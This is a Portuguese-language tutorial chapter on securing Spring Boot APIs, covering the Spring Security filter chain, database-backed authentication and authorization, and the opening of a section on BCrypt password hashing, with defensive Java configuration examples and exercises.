# Fase 6 — Segurança de aplicações

Dec 20, 2026 · @Eduardo Oliveira Rodrigues Cardoso

Esta fase ensina a proteger uma API: provar quem é o usuário, decidir o que ele pode fazer e blindar a aplicação contra os ataques mais comuns. São 11 tópicos com conceito, código, armadilhas, exercícios e um projeto de API com login, cadastro, recuperação de senha e perfis.

## Como estudar esta fase

Reserve de 4 a 6 semanas, com 1 a 2 horas por dia. Segurança é a área em que **"funcionou na minha máquina" não basta**: um erro silencioso vira vazamento de dados. A meta não é decorar configurações, e sim conseguir responder: *quem é este requisitante? como eu sei? o que ele pode fazer? e o que acontece se ele mentir?*

### Mapa da fase

| # | Tópico | Pergunta que ele responde | Tempo sugerido |
| --- | --- | --- | --- |
| 1 | Spring Security | Como o framework intercepta e protege requisições? | 4 a 5 dias |
| 2 | Autenticação e autorização | Quem é você? O que você pode fazer? | 3 dias |
| 3 | Password hashing (BCrypt) | Como guardar senhas sem poder lê-las? | 2 a 3 dias |
| 4 | JWT | Como provar identidade sem sessão no servidor? | 4 a 5 dias |
| 5 | OAuth 2.0 | Como delegar acesso sem entregar a senha? | 4 dias |
| 6 | OpenID Connect | Como fazer login usando outro provedor? | 3 dias |
| 7 | RBAC | Como organizar permissões por papéis? | 2 a 3 dias |
| 8 | Controle de permissões | Como proteger métodos e *dados de cada dono*? | 3 dias |
| 9 | CORS e CSRF | Quando o navegador ajuda e quando atrapalha? | 3 dias |
| 10 | Segurança de APIs | Rate limit, headers, validação, segredos, logs | 3 a 4 dias |
| 11 | OWASP | Quais são as falhas mais comuns e como evitá-las? | 3 a 4 dias |
| — | Projeto integrador | API com login, cadastro, recuperação e perfis | 1 a 2 semanas |

### Versões (confira sempre a documentação)

No fim de 2026, o **Spring Boot 4.x** vem com o **Spring Security 7.x**. A maior parte do que está aqui vale também para o Spring Security 6.x (Boot 3): a configuração é por **`SecurityFilterChain` com DSL de lambdas**, e o antigo `WebSecurityConfigurerAdapter` **não existe mais**. Pontos que mudam entre versões são sinalizados com "confira". A fonte de verdade é a [documentação do Spring Security](https://docs.spring.io/spring-security/reference/).

### Dependências do projeto

| Dependência | Para quê |
| --- | --- |
| Spring Security | Autenticação, autorização, CSRF, CORS, headers |
| OAuth2 Resource Server | Validar JWT/tokens em cada requisição |
| OAuth2 Client | Login "Entrar com Google/GitHub" (tópicos 5 e 6) |
| Validation | Validar entradas (já vista na Fase 4) |
| Spring Data JPA + PostgreSQL | Guardar usuários e papéis (Fase 5) |
| Spring Security Test | Testar rotas protegidas (aprofundado na Fase 7) |

```xml
<dependency>
    <groupId>org.springframework.boot</groupId>
    <artifactId>spring-boot-starter-security</artifactId>
</dependency>
<dependency>
    <groupId>org.springframework.boot</groupId>
    <artifactId>spring-boot-starter-oauth2-resource-server</artifactId>
</dependency>
<dependency>
    <groupId>org.springframework.security</groupId>
    <artifactId>spring-security-test</artifactId>
    <scope>test</scope>
</dependency>
```

> Os nomes dos *starters* mudaram em alguns casos no Boot 4 (houve reorganização de módulos). Se uma dependência não resolver, gere o projeto no [Initializr](https://start.spring.io) e compare.

### Os três pilares (e um aviso)

1. **Autenticação**: provar identidade ("sou a Ana").
2. **Autorização**: verificar permissão ("Ana pode cancelar este pedido?").
3. **Proteção**: reduzir o dano de ataques (injeção, XSS, força bruta, roubo de token).

**Aviso:** segurança não é uma camada que se "liga" no fim. Ela atravessa o projeto inteiro, e **nenhum material substitui revisão de código e testes**. Os exemplos aqui são didáticos: antes de produção, leia a documentação oficial e o [OWASP ASVS](https://owasp.org/www-project-application-security-verification-standard/).

---

## 1. Spring Security: a arquitetura

Antes de configurar qualquer coisa, entenda **onde** o Spring Security atua. Quase todo erro de configuração vem de não saber em que ponto da requisição cada peça entra.

### Ao adicionar o starter, o que muda?

Só de incluir `spring-boot-starter-security`, **toda a aplicação passa a exigir login**. O Boot cria um usuário `user` com senha aleatória (impressa no log de inicialização), habilita login por formulário e HTTP Basic, ativa CSRF e adiciona cabeçalhos de segurança. Isso é a **auto-configuração** da Fase 4 trabalhando: um padrão seguro, que você então substitui.

### Tudo é uma cadeia de filtros

O Spring Security é, essencialmente, **uma cadeia de filtros de servlet** (`Filter`) que roda **antes** do `DispatcherServlet`. Se a requisição não passa nos filtros, **o controller nunca é chamado**.

```text
Requisição HTTP
   │
   ▼
┌──────────────────────────────────────────┐
│ DelegatingFilterProxy / FilterChainProxy │   ← ponto de entrada do Security
│   escolhe UMA SecurityFilterChain        │
│   ┌────────────────────────────────────┐ │
│   │ SecurityContextHolderFilter        │ │  carrega o contexto de segurança
│   │ HeaderWriterFilter                 │ │  cabeçalhos de segurança
│   │ CorsFilter                         │ │  CORS
│   │ CsrfFilter                         │ │  proteção CSRF
│   │ (filtro de autenticação)           │ │  form login, Basic, Bearer JWT…
│   │ ExceptionTranslationFilter         │ │  401 / 403
│   │ AuthorizationFilter                │ │  regras de acesso (hasRole…)
│   └────────────────────────────────────┘ │
└──────────────────────────────────────────┘
   │
   ▼
DispatcherServlet → Controller
```

A ordem importa: primeiro **identifica** quem é, depois **decide** se pode. Para ver a cadeia real da sua aplicação, ative `logging.level.org.springframework.security=DEBUG`.

### As peças centrais

| Peça | Papel |
| --- | --- |
| `SecurityFilterChain` | Define **quais filtros** e **quais regras** valem para um conjunto de rotas |
| `Authentication` | Representa a identidade: *principal* (quem), *credentials* (prova), *authorities* (permissões) |
| `AuthenticationManager` | Recebe uma `Authentication` não confiável e devolve uma confiável (ou lança exceção) |
| `AuthenticationProvider` | Sabe validar **um tipo** de credencial (senha, JWT, etc.) |
| `UserDetailsService` | Carrega o usuário (de banco, LDAP…) pelo nome de login |
| `UserDetails` | Contrato do usuário: login, hash da senha, papéis, conta ativa/bloqueada |
| `PasswordEncoder` | Gera e confere hashes de senha |
| `SecurityContext` / `SecurityContextHolder` | Guarda o `Authentication` **da requisição atual** (por thread) |
| `GrantedAuthority` | Uma permissão (`ROLE_ADMIN`, `pedido:ler`) |

### Fluxo de um login por usuário e senha

```text
1. Filtro lê usuário+senha da requisição
2. Cria UsernamePasswordAuthenticationToken (NÃO autenticado)
3. AuthenticationManager (ProviderManager) pergunta aos AuthenticationProviders
4. DaoAuthenticationProvider:
     a. UserDetailsService.loadUserByUsername(login)  → UserDetails
     b. PasswordEncoder.matches(senhaDigitada, hashDoBanco)
5. Sucesso → novo Authentication AUTENTICADO, com authorities
6. Guardado no SecurityContextHolder → o resto da requisição "sabe" quem é
```

### Configuração mínima moderna

```java
@Configuration
@EnableWebSecurity
class SecurityConfig {

    @Bean
    SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
        http
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/api/publico/**").permitAll()
                .requestMatchers("/actuator/health/**").permitAll()
                .anyRequest().authenticated())
            .httpBasic(Customizer.withDefaults())
            .csrf(csrf -> csrf.disable());   // ATENÇÃO: só se a API não usa cookies (tópico 9)

        return http.build();
    }
}
```

Pontos de atenção:

- **A ordem das regras importa**: vale a **primeira que casar**. Coloque as específicas antes das genéricas e termine com `anyRequest()`.
- **Negar por padrão**: termine com `.anyRequest().authenticated()` (ou `denyAll()`), nunca com `permitAll()`.
- A DSL de lambdas é o padrão atual. O estilo antigo com `.and()` encadeado foi removido nas versões recentes.

### Mais de uma cadeia de filtros

Você pode ter cadeias diferentes para rotas diferentes, por exemplo, uma para a API (sem estado, JWT) e outra para uma área administrativa (com sessão):

```java
@Bean @Order(1)
SecurityFilterChain apiChain(HttpSecurity http) throws Exception {
    http.securityMatcher("/api/**")
        .authorizeHttpRequests(a -> a.anyRequest().authenticated())
        .sessionManagement(s -> s.sessionCreationPolicy(SessionCreationPolicy.STATELESS))
        .oauth2ResourceServer(o -> o.jwt(Customizer.withDefaults()));
    return http.build();
}

@Bean @Order(2)
SecurityFilterChain webChain(HttpSecurity http) throws Exception {
    http.authorizeHttpRequests(a -> a.anyRequest().authenticated())
        .formLogin(Customizer.withDefaults());
    return http.build();
}
```

A primeira cadeia cujo `securityMatcher` casa com a requisição **é a única usada**. Por isso a ordem (`@Order`) é crítica.

### Sessão: com estado ou sem estado

| Modelo | Como funciona | Quando usar |
| --- | --- | --- |
| **Com estado** (sessão) | Servidor guarda a sessão; navegador envia o cookie `JSESSIONID` | Aplicações web tradicionais (HTML renderizado no servidor) |
| **Sem estado** (stateless) | Cada requisição carrega seu token (JWT); o servidor não guarda nada | APIs REST consumidas por SPA, mobile e outros serviços |

Para APIs usaremos `STATELESS`. Isso escala melhor (qualquer instância atende qualquer requisição), mas muda como pensamos em logout e revogação (tópico 4).

### Lendo o usuário autenticado

```java
@GetMapping("/api/eu")
Map<String, Object> eu(Authentication auth) {          // injetado pelo Spring MVC
    return Map.of(
        "nome", auth.getName(),
        "papeis", auth.getAuthorities().stream().map(GrantedAuthority::getAuthority).toList());
}

@GetMapping("/api/perfil")
String perfil(@AuthenticationPrincipal UserDetails usuario) {
    return usuario.getUsername();
}
```

Fora de controllers, use `SecurityContextHolder.getContext().getAuthentication()`. Cuidado: o contexto fica **preso à thread**; em `@Async` ou `CompletableFuture` ele **não é propagado** sozinho (use `DelegatingSecurityContextExecutor` ou equivalente).

### Mais exemplos na prática

#### Uma configuração de API, comentada linha a linha

```java
@Configuration
@EnableWebSecurity
@EnableMethodSecurity                       // habilita @PreAuthorize (tópico 8)
class SecurityConfig {

    @Bean
    SecurityFilterChain api(HttpSecurity http, JwtAuthenticationConverter conversor) throws Exception {
        return http
            .securityMatcher("/api/**")                       // esta cadeia só vale para /api/**
            .csrf(AbstractHttpConfigurer::disable)            // API Bearer, sem cookies (tópico 9)
            .cors(Customizer.withDefaults())                  // usa o bean CorsConfigurationSource
            .sessionManagement(s -> s.sessionCreationPolicy(SessionCreationPolicy.STATELESS))
            .authorizeHttpRequests(a -> a
                .requestMatchers(HttpMethod.POST, "/api/auth/login", "/api/auth/cadastro").permitAll()
                .requestMatchers(HttpMethod.GET,  "/api/publico/**").permitAll()
                .requestMatchers("/api/admin/**").hasRole("ADMIN")
                .anyRequest().authenticated())                // nada escapa
            .oauth2ResourceServer(o -> o.jwt(j -> j.jwtAuthenticationConverter(conversor)))
            .exceptionHandling(e -> e
                .authenticationEntryPoint(this::naoAutenticado)
                .accessDeniedHandler(this::acessoNegado))
            .headers(h -> h.frameOptions(FrameOptionsConfig::deny))
            .build();
    }

    private void naoAutenticado(HttpServletRequest req, HttpServletResponse res, AuthenticationException ex)
            throws IOException { escrever(res, 401, "Não autenticado", req.getRequestURI()); }

    private void acessoNegado(HttpServletRequest req, HttpServletResponse res, AccessDeniedException ex)
            throws IOException { escrever(res, 403, "Acesso negado", req.getRequestURI()); }

    private void escrever(HttpServletResponse res, int status, String titulo, String caminho)
            throws IOException {
        res.setStatus(status);
        res.setContentType(MediaType.APPLICATION_PROBLEM_JSON_VALUE);
        res.setCharacterEncoding(StandardCharsets.UTF_8.name());
        res.getWriter().write("""
            {"type":"about:blank","title":"%s","status":%d,"instance":"%s"}"""
            .formatted(titulo, status, caminho));
    }
}
```

#### Vendo a cadeia de filtros de verdade

```yaml
logging:
  level:
    org.springframework.security: DEBUG
    org.springframework.security.web.FilterChainProxy: TRACE
```

```text
Securing GET /api/pedidos/1
Invoking DisableEncodeUrlFilter (1/12)
Invoking WebAsyncManagerIntegrationFilter (2/12)
Invoking SecurityContextHolderFilter (3/12)
Invoking HeaderWriterFilter (4/12)
Invoking CorsFilter (5/12)
Invoking BearerTokenAuthenticationFilter (6/12)
Invoking AnonymousAuthenticationFilter (9/12)
Invoking ExceptionTranslationFilter (11/12)
Invoking AuthorizationFilter (12/12)
Secured GET /api/pedidos/1
```

```java
@Component
class ListaFiltros implements ApplicationRunner {
    private final FilterChainProxy proxy;
    ListaFiltros(FilterChainProxy proxy) { this.proxy = proxy; }
    @Override public void run(ApplicationArguments args) {
        proxy.getFilterChains().forEach(c ->
            c.getFilters().forEach(f -> System.out.println(f.getClass().getSimpleName())));
    }
}
```

#### Duas cadeias: API sem estado e painel com formulário

```java
@Bean @Order(1)
SecurityFilterChain apiChain(HttpSecurity http) throws Exception {
    http.securityMatcher("/api/**")
        .sessionManagement(s -> s.sessionCreationPolicy(SessionCreationPolicy.STATELESS))
        .csrf(AbstractHttpConfigurer::disable)
        .authorizeHttpRequests(a -> a.anyRequest().authenticated())
        .oauth2ResourceServer(o -> o.jwt(Customizer.withDefaults()));
    return http.build();
}

@Bean @Order(2)
SecurityFilterChain painelChain(HttpSecurity http) throws Exception {
    http.securityMatcher("/painel/**")
        .authorizeHttpRequests(a -> a
            .requestMatchers("/painel/login", "/css/**", "/js/**").permitAll()
            .anyRequest().hasRole("ADMIN"))
        .formLogin(f -> f.loginPage("/painel/login").defaultSuccessUrl("/painel", true))
        .logout(l -> l.logoutUrl("/painel/logout").logoutSuccessUrl("/painel/login?saiu"))
        .rememberMe(r -> r.tokenValiditySeconds(604800).key("${app.remember.key}"));
    return http.build();
}

@Bean @Order(3)
SecurityFilterChain restoChain(HttpSecurity http) throws Exception {
    http.authorizeHttpRequests(a -> a.anyRequest().denyAll());   // tudo que sobrou é negado
    return http.build();
}
```

#### Liberando recursos estáticos sem passar pela cadeia

```java
@Bean
WebSecurityCustomizer ignorarEstaticos() {
    return web -> web.ignoring().requestMatchers("/favicon.ico", "/img/**", "/css/**");
}
```

Cuidado: o que é ignorado **não recebe nenhum filtro de segurança**, nem cabeçalhos de proteção. Para conteúdo que não é estático, use `permitAll()` em vez de `ignoring()`.

#### Usuários em memória, só para começar

```java
@Bean
UserDetailsService usuariosDeTeste(PasswordEncoder encoder) {
    UserDetails user = User.withUsername("ana")
        .password(encoder.encode("senha-de-teste-1"))
        .roles("USER").build();
    UserDetails admin = User.withUsername("root")
        .password(encoder.encode("senha-de-teste-2"))
        .roles("ADMIN", "USER").build();
    return new InMemoryUserDetailsManager(user, admin);
}
```

Isso é para **estudo e teste**. Em qualquer ambiente real, carregue do banco (tópico 2) e nunca deixe senhas no código.

#### Lendo o usuário autenticado em qualquer lugar

```java
@GetMapping("/api/eu")
Map<String, Object> eu(Authentication auth,
                       @AuthenticationPrincipal Jwt jwt,
                       @CurrentSecurityContext(expression = "authentication.name") String nome) {
    return Map.of("nome", nome, "sub", jwt.getSubject(),
                  "authorities", auth.getAuthorities().toString());
}
```

```java
@Service
class ContextoUsuario {
    String loginAtual() {
        Authentication a = SecurityContextHolder.getContext().getAuthentication();
        if (a == null || !a.isAuthenticated() || a instanceof AnonymousAuthenticationToken) {
            throw new IllegalStateException("sem usuário autenticado");
        }
        return a.getName();
    }
}
```

```java
// propagando o contexto para outra thread (@Async não leva o SecurityContext sozinho)
@Bean
Executor executorComSeguranca() {
    var ex = new ThreadPoolTaskExecutor();
    ex.initialize();
    return new DelegatingSecurityContextExecutor(ex);
}
```

#### Testando a cadeia

```java
@WebMvcTest(PedidoController.class)
class SecurityIT {

    @Autowired MockMvc mvc;

    @Test void semCredencialDa401() throws Exception {
        mvc.perform(get("/api/pedidos")).andExpect(status().isUnauthorized());
    }

    @Test @WithMockUser(username = "ana", roles = "USER")
    void usuarioComumNaoEntraNoAdmin() throws Exception {
        mvc.perform(get("/api/admin/usuarios")).andExpect(status().isForbidden());
    }

    @Test void comJwtDeAdminEntra() throws Exception {
        mvc.perform(get("/api/admin/usuarios")
                .with(jwt().authorities(new SimpleGrantedAuthority("ROLE_ADMIN"))))
           .andExpect(status().isOk());
    }

    @Test void publicoAbreSemToken() throws Exception {
        mvc.perform(get("/api/publico/catalogo")).andExpect(status().isOk());
    }
}
```

---

### Erros comuns

- **Desabilitar o CSRF "porque deu erro 403"** sem entender o motivo (tópico 9).
- **Rota pública esquecida** depois de `permitAll()` amplo demais (`"/**"`).
- Misturar `ROLE_` no lugar errado: `hasRole("ADMIN")` espera a authority `ROLE_ADMIN`; `hasAuthority("ADMIN")` espera exatamente `ADMIN` (tópico 7).
- Confiar **só** em esconder botões no front: o back-end tem que impor a regra.
- Achar que `/actuator/**` está protegido sem testar.

### Exercícios

1. Crie um projeto só com Web + Security, suba e **leia a senha gerada no log**. Acesse `/` e observe o redirecionamento ao login.
2. Ative `logging.level.org.springframework.security=DEBUG` e liste os filtros da cadeia na ordem em que aparecem.
3. Libere `/api/publico/**`, proteja o resto e confira com `curl` o status 200 / 401 / 403.
4. Crie duas cadeias (`/api/**` stateless e o restante com formulário) e prove que cada rota cai na cadeia certa.

---

## 2. Autenticação e autorização

São palavras parecidas com significados diferentes. Confundi-las é a origem de muitas falhas.

### Definições

| Conceito | Pergunta | Exemplo | Erro HTTP quando falha |
| --- | --- | --- | --- |
| **Autenticação** (*authN*) | Quem é você? | Login com e-mail e senha | **401 Unauthorized** |
| **Autorização** (*authZ*) | O que você pode fazer? | Só admin apaga usuários | **403 Forbidden** |

Apesar do nome, o **401** significa "não autenticado" (faltou identidade válida), e o **403** significa "autenticado, mas **sem permissão**". Uma API que devolve 403 para quem não enviou token está dando um sinal confuso ao cliente.

### Fatores de autenticação

| Fator | Exemplo |
| --- | --- |
| Algo que você **sabe** | Senha, PIN |
| Algo que você **tem** | Aplicativo autenticador (TOTP), chave de segurança (FIDO2/passkey) |
| Algo que você **é** | Biometria |

**MFA** (autenticação multifator) combina fatores diferentes. Senha + SMS reduz o risco, mas senha + app autenticador ou passkey é bem melhor. O Spring Security 7 trouxe suporte nativo a MFA (confira a documentação da sua versão).

### Autenticando usuários do banco

Passo 1: a entidade de usuário (resumida; segue a Fase 5).

```java
@Entity
@Table(name = "usuario")
class Usuario {
    @Id @GeneratedValue(strategy = GenerationType.IDENTITY)
    private Long id;

    @Column(nullable = false, unique = true)
    private String email;

    @Column(name = "senha_hash", nullable = false)
    private String senhaHash;                 // NUNCA a senha em texto puro

    @Column(nullable = false)
    private boolean ativo = true;

    @ManyToMany(fetch = FetchType.EAGER)
    @JoinTable(name = "usuario_papel",
        joinColumns = @JoinColumn(name = "usuario_id"),
        inverseJoinColumns = @JoinColumn(name = "papel_id"))
    private Set<Papel> papeis = new HashSet<>();
    // getters
}

@Entity
class Papel {
    @Id @GeneratedValue(strategy = GenerationType.IDENTITY) private Long id;
    @Column(nullable = false, unique = true) private String nome;     // "ADMIN", "USER"
    // getters
}
```

Passo 2: ensine o Spring a carregar o usuário.

```java
@Service
class UsuarioDetailsService implements UserDetailsService {

    private final UsuarioRepository repo;
    UsuarioDetailsService(UsuarioRepository repo) { this.repo = repo; }

    @Override
    public UserDetails loadUserByUsername(String email) {
        Usuario u = repo.findByEmailIgnoreCase(email)
            .orElseThrow(() -> new UsernameNotFoundException("Credenciais inválidas"));

        return User.builder()
            .username(u.getEmail())
            .password(u.getSenhaHash())
            .disabled(!u.isAtivo())
            .authorities(u.getPapeis().stream()
                .map(p -> new SimpleGrantedAuthority("ROLE_" + p.getNome()))
                .toList())
            .build();
    }
}
```

Observação de segurança: a mensagem de erro **não deve revelar** se o e-mail existe. Para o Spring, usuário inexistente e senha errada resultam em `BadCredentialsException` por padrão (a opção `hideUserNotFoundExceptions` vem ligada), e você deve manter isso.

Passo 3: o `PasswordEncoder` (tópico 3) e o `AuthenticationManager` para um login por endpoint:

```java
@Bean
PasswordEncoder passwordEncoder() {
    return new BCryptPasswordEncoder(12);
}

@Bean
AuthenticationManager authenticationManager(AuthenticationConfiguration cfg) throws Exception {
    return cfg.getAuthenticationManager();
}
```

Com um `UserDetailsService` e um `PasswordEncoder` como beans, o Boot monta sozinho o `DaoAuthenticationProvider`.

### Autenticação programática (endpoint de login)

Para APIs, o cliente envia JSON em vez de formulário. Você mesmo chama o `AuthenticationManager`:

```java
record LoginRequest(@NotBlank @Email String email, @NotBlank String senha) {}
record TokenResponse(String accessToken, String tokenType, long expiresIn) {}

@RestController
@RequestMapping("/api/auth")
class AuthController {

    private final AuthenticationManager authManager;
    private final TokenService tokens;

    AuthController(AuthenticationManager authManager, TokenService tokens) {
        this.authManager = authManager;
        this.tokens = tokens;
    }

    @PostMapping("/login")
    TokenResponse login(@Valid @RequestBody LoginRequest req) {
        Authentication auth = authManager.authenticate(
            UsernamePasswordAuthenticationToken.unauthenticated(req.email(), req.senha()));
        return tokens.emitir(auth);        // gera o JWT (tópico 4)
    }
}
```

`authenticate(...)` lança `AuthenticationException` se as credenciais forem inválidas; trate-a para devolver **401** com um corpo `ProblemDetail` (Fase 4).

```java
@RestControllerAdvice
class SegurancaExceptionHandler {
    @ExceptionHandler(AuthenticationException.class)
    ProblemDetail naoAutenticado(AuthenticationException ex) {
        var pd = ProblemDetail.forStatusAndDetail(HttpStatus.UNAUTHORIZED, "Credenciais inválidas");
        pd.setTitle("Não autenticado");
        return pd;
    }
}
```

### Entry point e handler de acesso negado

Erros disparados **dentro da cadeia de filtros** (antes do controller) **não passam** pelo `@RestControllerAdvice`. Para padronizar o corpo do 401 e do 403 na cadeia, configure:

```java
http.exceptionHandling(e -> e
    .authenticationEntryPoint((req, res, ex) -> escreverErro(res, 401, "Não autenticado"))
    .accessDeniedHandler((req, res, ex) -> escreverErro(res, 403, "Acesso negado")));
```

```java
private void escreverErro(HttpServletResponse res, int status, String msg) throws IOException {
    res.setStatus(status);
    res.setContentType(MediaType.APPLICATION_PROBLEM_JSON_VALUE);
    res.getWriter().write("{\"status\":%d,\"title\":\"%s\"}".formatted(status, msg));
}
```

### Autorização: onde decidir

| Onde | Mecanismo | Bom para |
| --- | --- | --- |
| Na cadeia de filtros | `authorizeHttpRequests` | Regras por **rota** e método HTTP |
| No método | `@PreAuthorize`, `@PostAuthorize` | Regras por **operação** e por **dado** (tópico 8) |
| No domínio | Verificação explícita no serviço | Regras complexas de negócio |

Use as três em camadas: a rota barra o óbvio, o método protege a operação e o domínio garante a regra de negócio.

### Mais exemplos na prática

#### Cadastro completo, com os cuidados certos

```java
public record CadastroRequest(
    @NotBlank @Email @Size(max = 180) String email,
    @NotBlank @Size(min = 10, max = 64) String senha,        // máximo por causa do BCrypt (tópico 3)
    @NotBlank @Size(max = 120) String nome) {

    @Override public String toString() { return "CadastroRequest[email=%s, senha=***]".formatted(email); }
}
```

```java
@Service
class CadastroService {

    private final UsuarioRepository repo;
    private final PapelRepository papeis;
    private final PasswordEncoder encoder;

    CadastroService(UsuarioRepository repo, PapelRepository papeis, PasswordEncoder encoder) {
        this.repo = repo; this.papeis = papeis; this.encoder = encoder;
    }

    @Transactional
    public void cadastrar(CadastroRequest req) {
        Papel user = papeis.findByNome("USER").orElseThrow();
        try {
            Usuario u = new Usuario(req.email().toLowerCase().trim(),
                                    encoder.encode(req.senha()),
                                    req.nome(),
                                    Set.of(user));                    // o PAPEL vem do servidor
            repo.saveAndFlush(u);
        } catch (DataIntegrityViolationException e) {
            // e-mail já existe: NÃO conte isso ao cliente (enumeração de usuários)
            log.info("tentativa de cadastro com e-mail existente");
        }
        // resposta idêntica nos dois casos; a confirmação vai por e-mail
    }
}
```

```java
@PostMapping("/api/auth/cadastro")
@ResponseStatus(HttpStatus.ACCEPTED)
void cadastrar(@Valid @RequestBody CadastroRequest req) { service.cadastrar(req); }
```

#### `UserDetailsService` com conta bloqueada e expirada

```java
@Service
class UsuarioDetailsService implements UserDetailsService {

    private final UsuarioRepository repo;
    UsuarioDetailsService(UsuarioRepository repo) { this.repo = repo; }

    @Override
    @Transactional(readOnly = true)
    public UserDetails loadUserByUsername(String email) {
        Usuario u = repo.findByEmailIgnoreCaseWithPapeis(email)
            .orElseThrow(() -> new UsernameNotFoundException("Credenciais inválidas"));

        return User.builder()
            .username(u.getEmail())
            .password(u.getSenhaHash())
            .disabled(!u.isAtivo())
            .accountLocked(u.getBloqueadoAte() != null && u.getBloqueadoAte().isAfter(Instant.now()))
            .credentialsExpired(u.getSenhaExpiraEm() != null && u.getSenhaExpiraEm().isBefore(Instant.now()))
            .authorities(authorities(u))
            .build();
    }

    private List<GrantedAuthority> authorities(Usuario u) {
        return u.getPapeis().stream()
            .flatMap(p -> Stream.concat(
                Stream.of(new SimpleGrantedAuthority("ROLE_" + p.getNome())),
                p.getPermissoes().stream().map(x -> new SimpleGrantedAuthority(x.getNome()))))
            .map(GrantedAuthority.class::cast)
            .toList();
    }
}
```

```java
@Query("select distinct u from Usuario u left join fetch u.papeis p left join fetch p.permissoes where lower(u.email) = lower(:email)")
Optional<Usuario> findByEmailIgnoreCaseWithPapeis(@Param("email") String email);
```

> `join fetch` aqui evita `LazyInitializationException` e N+1 em **toda** requisição autenticada (Fase 5, tópico 10).

#### `UserDetails` próprio, carregando o id

```java
public class UsuarioAutenticado implements UserDetails {

    private final Long id;
    private final String email;
    private final String senhaHash;
    private final boolean ativo;
    private final List<GrantedAuthority> authorities;

    public UsuarioAutenticado(Usuario u, List<GrantedAuthority> authorities) {
        this.id = u.getId(); this.email = u.getEmail(); this.senhaHash = u.getSenhaHash();
        this.ativo = u.isAtivo(); this.authorities = authorities;
    }

    public Long getId() { return id; }                       // o que faltava: o id, sem nova consulta
    @Override public String getUsername() { return email; }
    @Override public String getPassword() { return senhaHash; }
    @Override public Collection<? extends GrantedAuthority> getAuthorities() { return authorities; }
    @Override public boolean isEnabled() { return ativo; }
}
```

```java
@GetMapping("/api/eu/pedidos")
List<PedidoDto> meusPedidos(@AuthenticationPrincipal UsuarioAutenticado usuario) {
    return service.doUsuario(usuario.getId());
}
```

#### Contando falhas de login com eventos

```java
@Component
class TentativasDeLogin {

    private final UsuarioRepository repo;
    TentativasDeLogin(UsuarioRepository repo) { this.repo = repo; }

    @EventListener
    @Transactional
    public void falhou(AuthenticationFailureBadCredentialsException e) {
        String email = String.valueOf(e.getAuthentication().getName());
        repo.findByEmailIgnoreCase(email).ifPresent(u -> {
            u.registrarFalha();                                    // incrementa contador
            if (u.getFalhasLogin() >= 5) u.bloquearPor(Duration.ofMinutes(15));
            log.warn("falha de login email={} total={}", mascarar(email), u.getFalhasLogin());
        });
    }

    @EventListener
    @Transactional
    public void sucesso(AuthenticationSuccessEvent e) {
        repo.findByEmailIgnoreCase(e.getAuthentication().getName())
            .ifPresent(Usuario::zerarFalhas);
    }

    private String mascarar(String email) {
        int at = email.indexOf('@');
        return at <= 1 ? "***" : email.charAt(0) + "***" + email.substring(at);
    }
}
```

#### Troca de senha (exige a senha atual)

```java
public record TrocaSenhaRequest(@NotBlank String senhaAtual,
                                @NotBlank @Size(min = 10, max = 64) String novaSenha) {}
```

```java
@Transactional
public void trocarSenha(Long usuarioId, TrocaSenhaRequest req) {
    Usuario u = repo.findById(usuarioId).orElseThrow();

    if (!encoder.matches(req.senhaAtual(), u.getSenhaHash())) {
        throw new BadCredentialsException("Senha atual inválida");
    }
    if (encoder.matches(req.novaSenha(), u.getSenhaHash())) {
        throw new RegraDeNegocio("A nova senha deve ser diferente da atual");
    }

    u.definirSenha(encoder.encode(req.novaSenha()));
    u.incrementarTokenVersion();                 // invalida JWTs antigos (tópico 4)
    refreshTokens.revogarTodosDoUsuario(u.getId());
    eventos.publishEvent(new SenhaAlterada(u.getId(), u.getEmail()));   // e-mail de aviso
}
```

#### 401 e 403, lado a lado

```bash
# sem token
curl -i http://localhost:8080/api/pedidos
# HTTP/1.1 401  {"title":"Não autenticado","status":401}

# com token de USER tentando rota de ADMIN
curl -i -H "Authorization: Bearer $TOKEN_USER" http://localhost:8080/api/admin/usuarios
# HTTP/1.1 403  {"title":"Acesso negado","status":403}

# token expirado
curl -i -H "Authorization: Bearer $TOKEN_VELHO" http://localhost:8080/api/pedidos
# HTTP/1.1 401  WWW-Authenticate: Bearer error="invalid_token", error_description="Jwt expired at …"
```

---

### Erros comuns

- Mensagens diferentes para "e-mail não existe" e "senha errada" (permite **enumerar usuários**).
- Devolver 403 quando deveria ser 401, e vice-versa.
- Esquecer de checar `ativo`/conta bloqueada.
- Autenticar na rota de login e **não** limitar tentativas (força bruta, tópico 10).
- Usar `permitAll()` na rota de login **e** em outras por engano.

### Exercícios

1. Implemente `UsuarioDetailsService` com um repositório JPA e faça login via HTTP Basic.
2. Crie `POST /api/auth/login` que valida o JSON e devolve 401 em `ProblemDetail` quando falha.
3. Faça o 401 e o 403 **da cadeia de filtros** saírem no mesmo formato dos erros do controller.
4. Mostre por que "e-mail não encontrado" e "senha incorreta" devem devolver **a mesma mensagem**.

---

## 3. Password hashing e BCrypt

Se um banco de dados vaza (e um dia vazam), a diferença entre um desastre e um incômodo é **como as senhas foram guardadas**.

### Regras de ouro

1. **Nunca** guarde a senha em texto puro.
2. **Nunca** use criptografia reversível para senhas: se dá para decifrar, o atacante também decifra.
3. **Nunca** use hash rápido (MD5, SHA-1, SHA-256 puro). Eles são feitos para ser rápidos, e **rapidez ajuda quem ataca**: uma GPU testa bilhões por segundo.
4. Use um algoritmo **lento e adaptável**, projetado para senhas: **BCrypt**, **Argon2** ou **scrypt**.
5. Nunca invente o próprio esquema de hash.

### Hash, salt e custo

| Termo | O que é |
| --- | --- |
| **Hash** | Função de mão única: da senha sai um resumo; do resumo não se volta à senha |
| **Salt** | Valor aleatório **único por senha**, misturado antes do hash. Impede *rainbow tables* e faz duas senhas iguais terem hashes diferentes |
| **Fator de custo** (*work factor*) | Quão caro é calcular. Pode ser **aumentado** com o tempo, à medida que o hardware melhora |
| **Pepper** | Segredo global (fora do banco) misturado à senha. Opcional e avançado |

O **BCrypt** embute **salt e custo dentro do próprio hash**, então você guarda só uma coluna. Um hash BCrypt tem esta cara:

```text
$2a$12$KIXQ0eV3xk1Tq5mG9yJ0Zu8l1b0w5q1m0k8Z3pXy8m7b2Kc4d6Jea
 │   │  └──────────── salt (22 chars) + hash (31 chars) ────────┘
 │   └── custo: 2^12 = 4096 rodadas
 └────── versão do algoritmo
```

